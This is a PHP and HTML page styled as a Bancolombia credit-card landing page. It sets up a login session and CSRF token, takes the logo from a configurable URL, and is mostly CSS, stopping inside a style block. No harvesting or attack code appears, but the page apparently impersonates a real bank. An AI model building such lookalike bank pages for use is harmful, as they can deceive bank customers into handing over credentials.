<?php
declare(strict_types=1);
require __DIR__ . '/db.php';
iniciar_sesion_segura();
if (empty($_SESSION['login_csrf'])) {
    $_SESSION['login_csrf'] = bin2hex(random_bytes(32));
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
<!-- LOGO: pega entre comillas la URL de tu imagen. Se usa en PC y movil. -->
<script id="logo-config">
const LOGO_URL = "https://media.ffycdn.net/us/grupo-bancolombia-arquitectura-y-contenidos/4mTxbqxAtiZ5x8i3wdY1.webp";
</script>
  <meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0">
  <meta name="theme-color" content="#ffe52c"><meta name="description" content="Tarjetas de crédito pensadas para todo, hechas para ti.">
  <title>Tarjetas de crédito | Bancolombia</title>
  <link rel="stylesheet" href="tarjetas.css?v=apply10">
  <style>@import url('https://fonts.googleapis.com/css2?family=DM+Sans:wght@400;450;500;550;600;650;700&family=Manrope:wght@400;500;600;650;700;750;800&display=swap');
:root{--ink:#292927;--yellow:#ffe52c;--mint:#00be96;--muted:#62635f;--line:#deded9;--soft:#f6f6f5}*{box-sizing:border-box}html{scroll-behavior:smooth;scroll-padding-top:30px}body{margin:0;color:var(--ink);font-family:'DM Sans',Arial,sans-serif;font-size:16px;line-height:1.55}button,input,select{font:inherit}button,a,input{touch-action:manipulation}button,a{-webkit-tap-highlight-color:transparent}button{cursor:pointer;color:inherit}a{color:inherit;text-decoration:none}button{border:0;background:none}button:focus-visible,a:focus-visible,input:focus-visible,summary:focus-visible{outline:3px solid #078f78;outline-offset:5px}img{display:block;max-width:100%}.container{width:min(1240px,calc(100% - 80px));margin:auto}.skip{position:fixed;top:-100px;background:var(--yellow);z-index:20;padding:12px}.skip:focus{top:10px}.topbar{background:var(--ink);color:white;height:38px;font-size:14px}.top-inner{display:flex;justify-content:space-between;height:100%}.top-inner nav{display:flex;align-items:center;gap:0}.top-inner a,.top-inner button{display:flex;align-items:center;height:100%;padding:0 16px;font-size:14px}.top-inner a:first-child{margin-left:-16px}.top-inner .selected{background:#fff;color:var(--ink);font-weight:600}.mint-dot{width:6px;height:6px;display:inline-block;border-radius:50%;background:var(--mint);margin:0 0 6px 6px}.mainbar{height:106px;display:flex;align-items:center;justify-content:space-between;gap:30px}.brand{display:inline-flex;align-items:center;gap:9px;font-family:Manrope,Arial,sans-serif;font-size:43px;font-weight:800;letter-spacing:-2.5px;line-height:1}.brand-period{color:#e8c900;margin-left:-8px}.brand-icon{width:34px;display:flex;flex-direction:column;gap:4px;transform:rotate(-13deg);margin-right:2px}.brand-icon i{height:5px;background:var(--ink);border-radius:3px}.brand-icon i:nth-child(2){width:25px}.brand-icon i:last-child{width:17px}.desktop-nav{display:flex;gap:27px;font-size:14px}.desktop-nav a{padding:8px 0;border-bottom:2px solid transparent;white-space:nowrap}.desktop-nav a:hover{border-bottom-color:var(--yellow)}.header-actions{display:flex;align-items:center;gap:14px}.digital{border-radius:30px;background:var(--ink);color:#fff;font-size:13px;white-space:nowrap;padding:10px 15px}.virtual{display:flex;align-items:center;gap:14px;padding:5px 6px 5px 16px;box-shadow:0 1px 9px #00000012;border:1px solid #f0f0ee;border-radius:6px;font-size:13px;white-space:nowrap}.chevron{width:7px;height:7px;border-right:1.5px solid;border-bottom:1.5px solid;transform:rotate(45deg);margin-right:2px}.enter{padding:8px 19px;background:var(--yellow);border-radius:30px;font-weight:700}.menu-button{display:none;font-size:25px}.mobile-nav{background:var(--soft);padding:20px}.mobile-nav a,.mobile-nav button{display:block;padding:10px}.breadcrumbs{display:flex;align-items:center;gap:13px;font-size:13px;color:#92938e;padding:25px 0 29px}.breadcrumbs span:last-child{color:#4c4d49}.hero{display:grid;grid-template-columns:1fr 1.04fr;min-height:450px;align-items:center;gap:34px}.hero-copy{padding:30px 0 44px 25px}.eyebrow{font-size:11px;letter-spacing:1.9px;font-weight:700;display:block}.hero h1{font-family:Manrope,Arial,sans-serif;font-size:62px;letter-spacing:-2.8px;line-height:1.13;margin:19px 0 20px;font-weight:800}.title-dot{color:#e4c600}.hero-copy>p{font-size:18px;color:#565751;line-height:1.65;margin:0 0 28px}.button{display:inline-flex;align-items:center;justify-content:center;min-height:47px;border-radius:30px;padding:12px 27px;font-weight:700;font-size:14px;transition:background .15s,transform .15s}.yellow{background:var(--yellow);border:1px solid var(--yellow)}.yellow:hover{background:#f1d71e;transform:translateY(-1px)}.text-link{font-weight:650;font-size:14px;text-decoration:underline;text-underline-offset:4px;padding:10px 0}.hero-copy>.text-link{margin-left:23px}.hero-note{display:flex;align-items:center;gap:8px;font-size:12px;color:#74766e;margin-top:26px}.mini-check{border:1px solid #aaa;border-radius:50%;width:16px;height:16px;line-height:14px;text-align:center;font-size:11px;color:#555}.hero-art{height:448px;position:relative;isolation:isolate;margin-bottom:12px;background:#bddbe0}.hero-art>img{width:100%;height:100%;object-fit:cover;object-position:center;position:relative;z-index:-1}.photo-fallback{position:absolute;inset:0;z-index:-2;display:flex;align-items:center;justify-content:center;font:700 37px Manrope;text-align:center;color:#1d535a;background:linear-gradient(135deg,#c5e1e5,#edf4ed)}.ribbons{position:absolute;width:110%;height:240px;bottom:33px;left:-36px;overflow:visible;pointer-events:none}.ribbons path{stroke-width:14px;stroke-linecap:round}.image-label{position:absolute;bottom:18px;right:20px;font-size:11px;font-weight:500;background:#ffffffde;padding:6px 12px}.section-tabs{display:flex;position:relative;background:#fff;width:87%;margin:0 auto;transform:translateY(26px);box-shadow:0 2px 9px #0000000a;z-index:2}.section-tabs a{padding:17px 15px;text-align:center;flex:1;border-bottom:2px solid #aaa;font-size:14px}.section-tabs a.active,.section-tabs a:hover{border-bottom-color:var(--yellow);font-weight:600}.product-section{background:var(--soft);padding:82px 0 57px}.section-heading{display:flex;justify-content:space-between;align-items:end;gap:30px;margin-bottom:30px}h2{font:750 36px/1.25 Manrope,Arial,sans-serif;letter-spacing:-1.2px;margin:13px 0 20px}.section-heading h2{margin-bottom:0}.section-heading>p{color:var(--muted);font-size:14px;margin:0 0 3px}.product-card{display:grid;grid-template-columns:43% 57%;background:#fff;border:1px solid #eeefeb}.product-picture{position:relative;min-height:320px;background:#dde5de;overflow:hidden}.product-picture img{width:100%;height:100%;object-fit:cover;position:absolute}.picture-label{position:absolute;bottom:22px;left:24px;font-size:10px;font-weight:600;letter-spacing:1px;background:#fff;padding:8px 13px}.product-detail{padding:32px 40px}.pill{font-size:11px;background:#f5f5f1;padding:5px 11px;border-radius:20px}h3{font-family:Manrope,Arial,sans-serif;letter-spacing:-.45px}.product-detail h3{font-size:25px;margin:15px 0 12px}.product-detail>p{color:var(--muted);font-size:15px;max-width:520px}.product-points{display:flex;gap:30px;margin:24px 0 16px}.product-points>div{display:flex;align-items:center;gap:12px}.product-points div>span:last-child{font-size:11px;color:#71736b}.product-points strong{display:block;color:var(--ink);font-size:14px;font-weight:600}.line-icon{font-size:26px;color:#353630}.calendar-icon{font-size:31px}.benefits{display:grid;grid-template-columns:repeat(3,1fr);gap:55px;margin-top:42px}.benefits article{position:relative;padding-left:54px}.benefit-icon{position:absolute;top:3px;left:0;width:35px;height:35px;font-size:37px;line-height:1}.benefit-icon svg{width:35px;height:35px;stroke:var(--ink);stroke-width:1.5}.benefits h3{font-size:16px;margin:4px 0 9px}.benefits p{font-size:14px;line-height:1.7;color:var(--muted);margin:0}.sim-section{padding-top:85px;padding-bottom:85px;display:grid;grid-template-columns:30% 1fr;gap:65px;align-items:center}.sim-intro>p{font-size:15px;max-width:290px;color:var(--muted)}.sim-side-note{display:flex;gap:11px;border-top:1px solid var(--line);margin-top:29px;padding-top:23px}.sim-side-note p{font-size:12px;color:#74766e;margin:0}.outline-circle{border:1px solid;border-radius:50%;min-width:20px;height:20px;text-align:center;font-size:13px;line-height:19px}.demo-tag{font-size:10px;text-transform:uppercase;letter-spacing:.7px;display:inline-block;margin-top:22px;color:#777}.calculator{border:1px solid #dedfd7;display:grid;grid-template-columns:1fr 1fr;border-radius:8px;overflow:hidden;box-shadow:0 6px 24px #00000004}.calc-fields{padding:30px}.calc-fields>label{font-size:14px;font-weight:600;display:block}.amount-input{display:flex;align-items:center;gap:8px;border:1px solid #9c9f93;border-radius:4px;padding:9px 12px;margin-top:12px}.amount-input input{width:100%;min-width:0;border:0;outline:none;font-size:24px;font-weight:600;background:transparent}.amount-input>span:last-child{font-size:10px;color:#85877e}.field-error{font-size:11px;color:#aa3027;margin:3px 0;min-height:16px}input[type=range]{width:100%;accent-color:#282923;height:5px;cursor:pointer;margin:10px 0 12px}.range-labels{display:flex;justify-content:space-between;color:#85877f;font-size:10px}.term-label{margin-top:28px}.term-options{display:flex;gap:7px;margin-top:13px}.term-options button{border:1px solid #bcbeb5;border-radius:20px;flex:1;padding:7px 3px;font-size:12px}.term-options .active{background:var(--yellow);border-color:var(--yellow);font-weight:700}.rate-line{display:flex;align-items:center;justify-content:space-between;font-size:11px;margin-top:31px;gap:8px}.rate-line>div{display:flex;gap:4px;align-items:center}.rate-line input{width:60px;font-size:13px;border:1px solid #caccc2;padding:5px;border-radius:4px}.calc-result{background:#f8f9f3;padding:29px 25px}.result-label{font-size:12px}.calc-result>strong{display:block;font:800 33px/1.3 Manrope,sans-serif;letter-spacing:-1.4px;margin:8px 0}.result-currency{font-size:10px;color:var(--muted)}.result-breakdown{border-top:1px solid #dedfd7;margin-top:23px;padding-top:11px}.result-breakdown p{display:flex;justify-content:space-between;gap:12px;font-size:10px;margin:9px 0}.result-breakdown b{font-size:11px;white-space:nowrap;font-weight:600}.calc-result>.button{width:100%;margin-top:17px;font-size:12px;min-height:42px;padding:10px}.calc-result>.text-link{display:block;width:100%;text-align:center;font-size:11px}.fine-print{font-size:10px;line-height:1.6;color:#818379;margin-bottom:0}.requirements{background:#f7f7f5;padding:65px 0}.requirements-grid{display:grid;grid-template-columns:1fr 1fr;gap:100px}.requirements-grid>div>p{color:var(--muted);font-size:15px;max-width:390px}.requirements-grid .button{margin-top:12px}.requirements-list article{display:flex;gap:23px;padding:19px 0;border-bottom:1px solid var(--line)}.requirements-list article:first-child{padding-top:3px}.requirements-list article>span{font:650 18px Manrope;padding-top:3px;text-decoration:underline;text-decoration-color:var(--yellow);text-decoration-thickness:6px;text-underline-offset:3px}.requirements-list h3{font-size:17px;margin:0 0 7px}.requirements-list p{color:var(--muted);font-size:13px;margin:0}.faq{max-width:900px;padding-top:70px;padding-bottom:80px}.faq h2{margin-bottom:30px}.faq details{border-bottom:1px solid var(--line);padding:20px 0}.faq summary{font-size:15px;font-weight:600;cursor:pointer;list-style:none;padding-right:30px;position:relative}.faq summary::after{content:'+';position:absolute;right:0;font-size:24px;font-weight:400;top:-6px}.faq details[open] summary::after{content:'−'}.faq details p{font-size:14px;color:var(--muted);max-width:740px;margin-bottom:5px}footer{background:#282926;color:#fff;padding:35px 0 20px}.footer-top{display:flex;align-items:center;gap:40px;padding-bottom:30px}.footer-top .brand-icon i{background:#fff}.footer-top p{font-size:14px;flex:1;color:#d2d3cb}.footer-top>a:last-child{font-size:13px;text-decoration:underline;text-underline-offset:4px}.footer-bottom{border-top:1px solid #55564e;padding-top:18px;display:flex;justify-content:space-between;color:#b0b2a7;font-size:10px}.help-button{position:fixed;right:25px;bottom:25px;width:54px;height:54px;border:5px solid var(--yellow);border-radius:50%;background:#fff;box-shadow:0 2px 12px #00000015;z-index:4;display:grid;place-items:center}.help-button svg{width:30px;height:30px;stroke:#45463f;stroke-width:1.5}dialog{border:0;border-radius:12px;box-shadow:0 25px 100px #0003;padding:26px;width:min(510px,calc(100% - 32px));max-height:88vh;color:var(--ink)}dialog::backdrop{background:#171b1b88;backdrop-filter:blur(3px)}.modal-heading{display:flex;align-items:center;justify-content:space-between;padding-bottom:16px;border-bottom:1px solid var(--line)}.small-brand{font-size:30px}.small-brand .brand-period{margin-left:-5px}.modal-heading button{font-size:20px;padding:5px 10px}dialog h2{font-size:26px;margin:24px 0 12px}dialog p{font-size:14px;color:var(--muted)}dialog label{font-size:13px;display:block;margin-top:16px;font-weight:600}dialog input,dialog select{display:block;width:100%;border:1px solid #b8bbb0;border-radius:5px;padding:10px 12px;background:#fff;margin-top:6px}dialog select{appearance:none;background-image:url("data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='12' height='8'%3E%3Cpath d='m1 1 5 5 5-5' fill='none' stroke='%23333' stroke-width='1.5'/%3E%3C/svg%3E");background-repeat:no-repeat;background-position:right 14px center}dialog .button{margin-top:22px;width:100%}.saved-card{border:1px solid var(--line);border-radius:6px;padding:17px;margin-top:15px}.saved-card h3{font-size:18px;margin:0}.saved-card p{margin:8px 0;font-size:12px}.saved-actions{display:flex;justify-content:space-between;gap:15px}.saved-actions button{font-size:12px;text-decoration:underline}.form-summary{background:var(--soft);padding:16px;margin-top:20px;border-left:3px solid var(--yellow)}.form-summary p{margin:4px 0}.success-icon{border-radius:50%;background:var(--yellow);font-size:30px;width:60px;height:60px;display:grid;place-items:center;margin-top:22px}.toast{position:fixed;bottom:28px;left:50%;transform:translate(-50%,15px);background:var(--ink);color:white;padding:13px 22px;border-radius:7px;font-size:14px;opacity:0;pointer-events:none;transition:.2s;z-index:20;max-width:90%;text-align:center}.toast.visible{opacity:1;transform:translate(-50%,0)}
@media(min-width:1500px){.container{width:min(1370px,calc(100% - 100px))}.hero-art{height:470px}.hero h1{font-size:68px}.hero{min-height:480px}.desktop-nav{gap:37px}.mainbar{height:115px}}
@media(max-width:1200px){.container{width:calc(100% - 64px)}.desktop-nav{gap:17px;font-size:12px}.mainbar{gap:20px}.virtual{display:none}.hero h1{font-size:54px}.hero-copy{padding-left:0}.hero-art{height:410px}.hero-copy>.text-link{display:block;margin-left:0;margin-top:5px}.hero-note{font-size:11px}.sim-section{gap:30px;grid-template-columns:29% 1fr}.calc-fields{padding:22px}.calc-result{padding:24px 20px}.calc-result>strong{font-size:29px}.product-points{gap:18px}.product-detail{padding:28px}.benefits{gap:30px}}
@media(max-width:850px){.topbar nav:nth-child(2){display:none}.top-inner a{font-size:12px;padding:0 12px}.desktop-nav{display:none}.mainbar{height:85px}.menu-button{display:block}.virtual{display:flex}.hero{gap:25px;min-height:380px}.hero h1{font-size:42px;letter-spacing:-1.8px}.hero-copy>p{font-size:16px}.hero-art{height:370px}.eyebrow{font-size:10px;letter-spacing:1.4px}.hero-note{max-width:220px}.hero-copy{padding:20px 0}.ribbons{height:180px;left:-10px}.image-label{font-size:9px;right:10px;bottom:12px}.section-heading>p{max-width:260px}.section-heading h2,h2{font-size:29px}.product-card{grid-template-columns:40% 60%}.product-detail h3{font-size:21px}.product-points{display:grid;gap:12px}.benefits{gap:20px}.benefits article{padding-left:0;padding-top:43px}.benefit-icon{top:0}.sim-section{grid-template-columns:1fr;padding:60px 0}.sim-intro>p{max-width:none}.sim-intro h2 br{display:none}.sim-side-note{max-width:600px;margin-top:15px;padding-top:15px}.demo-tag{margin-top:12px}.calculator{max-width:750px;width:100%}.calc-fields{padding:30px}.calc-result{padding:30px}.requirements-grid{gap:40px}.footer-top{gap:25px}}
@media(max-width:580px){.container{width:calc(100% - 40px)}.topbar{height:33px}.top-inner a{font-size:10px;padding:0 10px}.top-inner a:first-child{margin-left:-10px}.mainbar{height:76px;gap:10px}.brand{font-size:35px}.brand-icon{width:28px}.brand-icon i{height:4px}.digital{display:none}.virtual{font-size:11px;padding-left:10px;gap:8px}.enter{padding:7px 13px}.header-actions{gap:8px}.breadcrumbs{padding:16px 0 23px;gap:10px;font-size:11px}.hero{grid-template-columns:1fr;gap:24px}.hero-copy{padding:6px 0 0}.hero h1{font-size:47px;margin-top:13px}.hero-copy>p{font-size:16px;margin-bottom:21px}.hero-copy>.text-link{display:inline-block;margin:0 0 0 19px;font-size:12px}.hero-copy>.button{font-size:12px;padding:12px 22px}.hero-note{margin-top:19px;max-width:none}.hero-art{height:300px;margin:0}.hero-art>img{object-position:50% 44%}.ribbons{height:160px;bottom:15px;width:107%;left:-15px}.section-tabs{width:100%;transform:translateY(23px)}.section-tabs a{font-size:10px;padding:14px 7px}.product-section{padding:60px 0 38px}.section-heading{display:block;margin-bottom:24px}.section-heading h2{font-size:28px}.section-heading>p{margin-top:16px;max-width:none}.product-card{grid-template-columns:1fr}.product-picture{min-height:210px}.product-detail{padding:24px}.product-detail h3{font-size:22px}.product-detail>p{font-size:14px}.product-points{display:flex;gap:22px}.product-points strong{font-size:12px}.product-points div>span:last-child{font-size:10px}.benefits{grid-template-columns:1fr;gap:27px;margin-top:32px}.benefits article{padding:0 0 0 53px}.benefits h3{margin-top:0}.benefits p{font-size:13px}.sim-section{padding:45px 0;gap:25px}.calculator{grid-template-columns:1fr}.calc-fields,.calc-result{padding:25px}.calc-result>strong{font-size:37px}.result-breakdown p,.result-breakdown b{font-size:12px}.fine-print{font-size:11px}.calc-result>.button{font-size:14px}.calc-result>.text-link{font-size:12px}.result-label{font-size:13px}.requirements{padding:42px 0}.requirements-grid{grid-template-columns:1fr;gap:30px}.requirements-grid h2 br{display:none}.requirements-list article{gap:18px}.faq{padding-top:45px;padding-bottom:50px}.faq summary{font-size:14px}.faq h2{font-size:28px}.footer-top{flex-wrap:wrap;gap:15px}.footer-top p{flex-basis:65%;font-size:12px}.footer-top>a:last-child{margin-left:0}.footer-bottom{display:block;font-size:9px}.footer-bottom span{display:block;margin-bottom:8px}.help-button{width:46px;height:46px;right:15px;bottom:15px;border-width:4px}.help-button svg{width:26px;height:26px}.eyebrow{font-size:9px}.term-options button{font-size:13px}}
@media(prefers-reduced-motion:reduce){html{scroll-behavior:auto}*{transition:none!important}}
.category-tabs{display:flex;position:relative;background:#fff;width:100%;margin:0 auto;transform:none;box-shadow:0 2px 9px #0000000a;z-index:2;overflow-x:auto;scrollbar-width:none}.category-tabs::-webkit-scrollbar{display:none}.category-tabs button{padding:17px 15px;text-align:center;flex:1 0 145px;border-bottom:3px solid transparent;font-size:18px;white-space:nowrap;color:#3d3e3a}.category-tabs button.active,.category-tabs button:hover{border-bottom-color:var(--yellow);font-weight:600}.hero-section .container{width:100%;max-width:none}.hero-section .container>.breadcrumbs,.hero-section .hero{width:min(1240px,calc(100% - 80px));margin-left:auto;margin-right:auto}.hero-section .section-tabs{margin-top:4px}.product-section{background:#fff;padding:38px 0 57px}.product-section>.container>.section-heading{display:none}.product-card{display:block;width:min(508px,100%);background:#fff;border:1px solid #e5e5e2;box-shadow:0 2px 8px #00000012}.product-picture{height:132px;min-height:132px;background:#eee;overflow:hidden;position:relative}.product-picture img{width:100%;height:100%;object-fit:cover;object-position:center 42%;position:absolute}.product-picture .picture-label{display:none}.product-detail{padding:17px 20px 0;text-align:center}.product-detail h3{font-size:23px;margin:0 0 40px;font-weight:750}.product-detail>p{color:#353632;font-size:18px;line-height:1.7;max-width:450px;margin:0 auto 32px}.product-detail>.text-link{display:inline-block;font-size:18px;font-weight:650;text-underline-offset:3px;margin-bottom:19px}.product-actions{display:flex;align-items:center;justify-content:center;border-top:1px solid #d4d4d0;min-height:73px;margin:0}.product-action{display:flex;align-items:center;justify-content:center;gap:13px;flex:1;height:72px;font-size:19px;font-weight:750}.product-action:hover span:first-child{text-decoration:underline;text-underline-offset:4px}.external-icon{width:37px;height:37px;border:1px solid #deded9;border-radius:50%;display:grid;place-items:center;font-size:22px;font-weight:400;color:#41423d;box-shadow:0 1px 4px #0000000a}.arrow-icon{width:46px;height:46px;background:var(--yellow);border-radius:50%;display:grid;place-items:center;font-size:25px;font-weight:400}.action-divider{height:45px;width:1px;background:#d4d4d0}.empty-category{width:min(508px,100%);padding:36px 20px;border:1px solid #e5e5e2;color:var(--muted);text-align:center;margin:0}.product-card[hidden],.empty-category[hidden]{display:none!important}@media(max-width:580px){.hero-section .container>.breadcrumbs,.hero-section .hero{width:calc(100% - 40px)}.category-tabs button{font-size:14px;flex:0 0 112px;padding:15px 8px}.product-section{padding-top:28px}.product-detail{padding:17px 18px 0}.product-detail h3{font-size:21px;margin-bottom:27px}.product-detail>p{font-size:15px;line-height:1.65;margin-bottom:27px}.product-detail>.text-link{font-size:16px;margin-bottom:15px}.product-action{font-size:16px;gap:9px;height:66px}.product-actions{min-height:67px}.external-icon{width:33px;height:33px}.arrow-icon{width:42px;height:42px}}.hero-section .container>.breadcrumbs,.hero-section .hero{width:min(1660px,calc(100% - 10%));margin-left:auto;margin-right:auto}.hero-section .breadcrumbs{padding:25px 0 30px;gap:14px;font-size:14px;color:#92938e}.hero-section .breadcrumbs .current{color:#41423f}.hero-section .hero{grid-template-columns:1.12fr .98fr;min-height:546px;gap:30px;align-items:center}.hero-copy{padding:0;align-self:center}.hero h1{font-size:84px;letter-spacing:-3.4px;line-height:1.05;margin:0 0 8px}.hero-copy>p{font-size:20px;line-height:1.42;max-width:650px;margin:0;color:#3f403c}.hero-art{height:546px;margin:0;background:#d6e8f5}.hero-art>img{object-position:center}.ribbons{width:110%;height:280px;bottom:100px;left:-36px}.hero-section .section-tabs.category-tabs{width:min(1390px,calc(100% - 12%));margin:-39px auto 0;transform:none;position:relative}.product-section{padding-top:34px}@media(max-width:850px){.hero-section .container>.breadcrumbs,.hero-section .hero{width:calc(100% - 48px)}.hero-section .hero{grid-template-columns:1fr;min-height:0;gap:24px}.hero-copy{padding:12px 0 0}.hero h1{font-size:58px}.hero-copy>p{font-size:18px}.hero-art{height:370px}.ribbons{height:235px;bottom:48px;left:-18px}.hero-section .section-tabs.category-tabs{width:calc(100% - 48px);margin:-22px auto 0}.category-tabs button{flex:0 0 150px}}@media(max-width:580px){.hero-section .container>.breadcrumbs,.hero-section .hero{width:calc(100% - 40px)}.hero-section .breadcrumbs{padding:20px 0 22px}.hero h1{font-size:47px;letter-spacing:-1.8px}.hero-copy>p{font-size:16px}.hero-art{height:300px}.ribbons{height:190px;bottom:43px;left:-12px}.hero-section .section-tabs.category-tabs{width:calc(100% - 40px);margin:-18px auto 0}.category-tabs button{font-size:14px;flex:0 0 115px;padding:15px 8px}}</style>
<style id="reference-layout">
/* Composicion de la pagina de creditos */
.container{width:min(1440px,calc(100% - 64px))}
.topbar{height:40px}
.mainbar{height:100px;gap:24px}
.mainbar .brand{font-size:36px;flex:0 0 220px}
.desktop-nav{gap:28px;font-size:14px}
.header-actions{gap:18px}
.hero-section{padding-bottom:0;background:#fff}
.hero-section .container{width:100%;max-width:none}
.hero-section .container>.breadcrumbs{width:min(1440px,calc(100% - 64px));padding:30px 0 28px;font-size:13px;gap:12px}
.hero-section .hero{width:min(1344px,calc(100% - 112px));margin:0 auto;grid-template-columns:minmax(0,1fr) minmax(0,620px);min-height:455px;gap:64px}
.hero-section .hero-copy{padding:0 0 35px;align-self:center}
.hero-section .hero h1{font-size:64px;line-height:1.12;letter-spacing:-2.4px;margin:0 0 12px;font-weight:800}
.hero-section .hero-copy>p{max-width:520px;font-size:17px;line-height:1.5;margin:0;color:#353632}
.hero-section .hero-art{width:100%;height:455px;margin:0;background:#e4eef6;isolation:auto}
.hero-section .hero-art>img{position:relative;z-index:0;object-fit:cover;object-position:center;width:100%;height:100%}
.hero-section .photo-fallback{display:none}
.hero-section .ribbons{display:none}
.hero-section .section-tabs.category-tabs{width:min(1150px,calc(100% - 112px));margin:-32px auto 0;min-height:56px;position:relative;z-index:2;box-shadow:0 2px 5px #00000012;border:1px solid #f0f0ee;border-bottom:1px solid #383934;background:#fff}
.category-tabs button{flex:1 0 0;min-width:110px;font-size:16px;font-weight:400;min-height:55px;padding:15px 12px;border-bottom:2px solid transparent;margin-bottom:-1px}
.category-tabs button.active{font-weight:600;border-bottom-color:var(--yellow)}
.category-tabs button:hover{background:#fcfcfa}
.product-section{background:#f7f7f7;padding:30px 0 50px;margin-top:30px}
.product-section>.container{width:min(1320px,calc(100% - 112px))}
.product-card{width:min(416px,100%);margin:0;border:1px solid #e8e8e6;box-shadow:0 2px 5px #00000006}
.product-picture{height:110px;min-height:110px}
.product-picture img{object-position:center 43%}
.product-detail{padding:19px 17px 0}
.product-detail h3{font-size:20px;line-height:1.4;letter-spacing:-.5px;font-weight:750;margin:0 0 34px}
.product-detail>p{font-size:16px;line-height:1.6;margin:0 auto 24px;max-width:375px}
.product-detail>.text-link{font-size:16px;line-height:1.5;margin:0 0 16px;padding:8px 0}
.product-actions{min-height:66px}
.product-action{font-size:16px;gap:11px;height:66px}
.arrow-icon{width:41px;height:41px;font-size:24px}
.external-icon{width:34px;height:34px;font-size:21px}
.action-divider{height:38px}
.empty-category{width:min(416px,100%);background:#fff}
.benefits{margin-top:48px;padding-top:32px;border-top:1px solid #e5e5e2}
@media(max-width:1250px){
.mainbar .brand{flex-basis:150px}.desktop-nav{gap:18px;font-size:13px}.header-actions{gap:10px}.virtual{display:flex;font-size:12px;gap:9px}.digital{font-size:12px}
.hero-section .hero{grid-template-columns:1fr 1fr;gap:40px;min-height:405px}.hero-section .hero-art{height:405px}.hero-section .hero h1{font-size:56px}.hero-section .hero-copy>p{font-size:16px}
}
@media(max-width:1000px){
.mainbar .brand{flex-basis:auto}.desktop-nav{display:none}.menu-button{display:block}.hero-section .hero{gap:30px;width:calc(100% - 64px);min-height:370px;grid-template-columns:1fr 1fr}.hero-section .hero-art{height:370px}.hero-section .hero h1{font-size:50px}.hero-section .hero-copy{padding-bottom:20px}
.hero-section .section-tabs.category-tabs{width:calc(100% - 80px)}.category-tabs button{flex:1 0 120px}.product-section>.container{width:calc(100% - 64px)}
}
@media(max-width:650px){
.container{width:calc(100% - 40px)}.topbar{height:34px}.mainbar{height:80px;gap:12px}.mainbar .brand{font-size:30px}.digital{display:none}.virtual{display:flex;font-size:11px;padding-left:10px;gap:7px}.enter{padding:7px 12px}.header-actions{gap:8px}
.hero-section .container>.breadcrumbs{width:calc(100% - 40px);padding:20px 0 25px;font-size:12px}.hero-section .hero{width:calc(100% - 40px);grid-template-columns:1fr;gap:26px;min-height:0}.hero-section .hero-copy{padding:0 0 2px}.hero-section .hero h1{font-size:44px;letter-spacing:-1.6px;margin-bottom:10px}.hero-section .hero-copy>p{font-size:16px;line-height:1.5;max-width:480px}.hero-section .hero-art{height:auto;aspect-ratio:1.37}
.hero-section .section-tabs.category-tabs{width:calc(100% - 40px);margin:-20px auto 0;min-height:53px}.category-tabs button{min-height:52px;flex:0 0 112px;font-size:14px;padding:13px 10px}.product-section{margin-top:22px;padding-top:24px}.product-section>.container{width:calc(100% - 40px)}.product-card{margin:0 auto}.product-picture{height:116px;min-height:116px}.product-detail h3{font-size:20px;margin-bottom:26px}.product-detail>p{font-size:15px;margin-bottom:20px}.benefits{gap:28px;margin-top:35px}
}
</style>
<style id="text-header-layout">.topbar{height:50px;font-size:16px}.topbar .container{width:min(100%,1800px);padding:0 16px}.top-inner nav{align-items:stretch}.top-inner a{font-size:16px;padding:0 14px;white-space:nowrap}.top-inner a:first-child{margin-left:0}.top-inner .selected{background:#fff}.top-special{gap:14px}.blog-link{display:flex;align-items:center}.blog-link .mint-dot{margin:0 0 5px 0}.mainbar.container{width:min(100%,1800px);padding-left:40px;padding-right:40px;height:100px}.mainbar .brand{flex:0 0 auto;font-size:43px}.desktop-nav{gap:32px;font-size:16px}.desktop-nav a{padding:10px 0;white-space:nowrap}.header-actions{gap:20px}.header-actions .digital{display:inline-flex;align-items:center;color:#fff;padding:12px 20px;border-radius:28px;font-size:14px}.header-actions .virtual{display:flex;align-items:center;gap:14px;padding:6px 7px 6px 18px;border-radius:7px;font-size:14px}.header-actions .enter{padding:10px 20px}.mobile-nav{display:none!important}@media(max-width:1150px){.mainbar.container{padding-left:24px;padding-right:24px}.desktop-nav{gap:18px;font-size:14px}.header-actions{gap:10px}.header-actions .virtual{font-size:12px}.topbar .top-inner a{padding:0 10px;font-size:14px}}@media(max-width:850px){.mainbar.container{height:auto;min-height:82px;flex-wrap:wrap;padding-top:12px;padding-bottom:12px}.mainbar .brand{font-size:34px}.desktop-nav{display:flex;order:3;flex:1 0 100%;overflow-x:auto;gap:22px;padding-top:8px}.header-actions .virtual{display:none}.header-actions .digital{font-size:12px;padding:10px 14px}.topbar .top-inner{overflow-x:auto}.topbar .top-inner nav:nth-child(2){display:flex}}@media(max-width:580px){.topbar{height:42px}.topbar .container{padding:0 8px}.topbar .top-inner a{font-size:12px;padding:0 8px}.top-special{gap:7px}.mainbar.container{padding-left:18px;padding-right:18px}.header-actions .digital{display:none}.desktop-nav{gap:18px;font-size:13px}.desktop-nav a{padding:6px 0}}</style>
<style id="text-footer-layout">.text-footer{background:#2b2a28;color:#fff;padding:58px 28px 72px;margin-top:0;font-size:14px;line-height:1.45}.text-footer-grid{width:min(1380px,100%);margin:0 auto;display:grid;grid-template-columns:1.05fr 2.15fr 1.05fr 1.7fr;gap:28px;align-items:start}.text-footer section{min-width:0}.text-footer h2{font:700 20px/1.3 'DM Sans',Arial,sans-serif;letter-spacing:-.3px;margin:0 0 52px;color:#fff}.text-footer p{margin:0 0 20px;color:#f5f5f4}.text-footer .legal-columns{display:grid;grid-template-columns:1fr 1fr;gap:24px}.text-footer-note{border-left:1px solid #b7b7b4;min-height:180px;padding:48px 0 0 25px}.text-footer-note p:first-child{margin-bottom:30px}.text-footer-note strong{letter-spacing:.5px;text-decoration:underline;text-underline-offset:3px}.text-footer-note p:last-child{margin-top:35px}@media(max-width:1050px){.text-footer-grid{grid-template-columns:1fr 1fr;gap:40px}.text-footer h2{margin-bottom:25px}.text-footer-note{padding-top:10px}}@media(max-width:600px){.text-footer{padding:40px 22px}.text-footer-grid{grid-template-columns:1fr;gap:28px}.text-footer h2{margin-bottom:18px}.text-footer .legal-columns{grid-template-columns:1fr 1fr;gap:16px}.text-footer-note{border-left:0;border-top:1px solid #888;padding:25px 0 0;min-height:0}.text-footer p{font-size:13px;margin-bottom:14px}}</style>
<style id="mobile-credit-layout">
@media(max-width:650px){
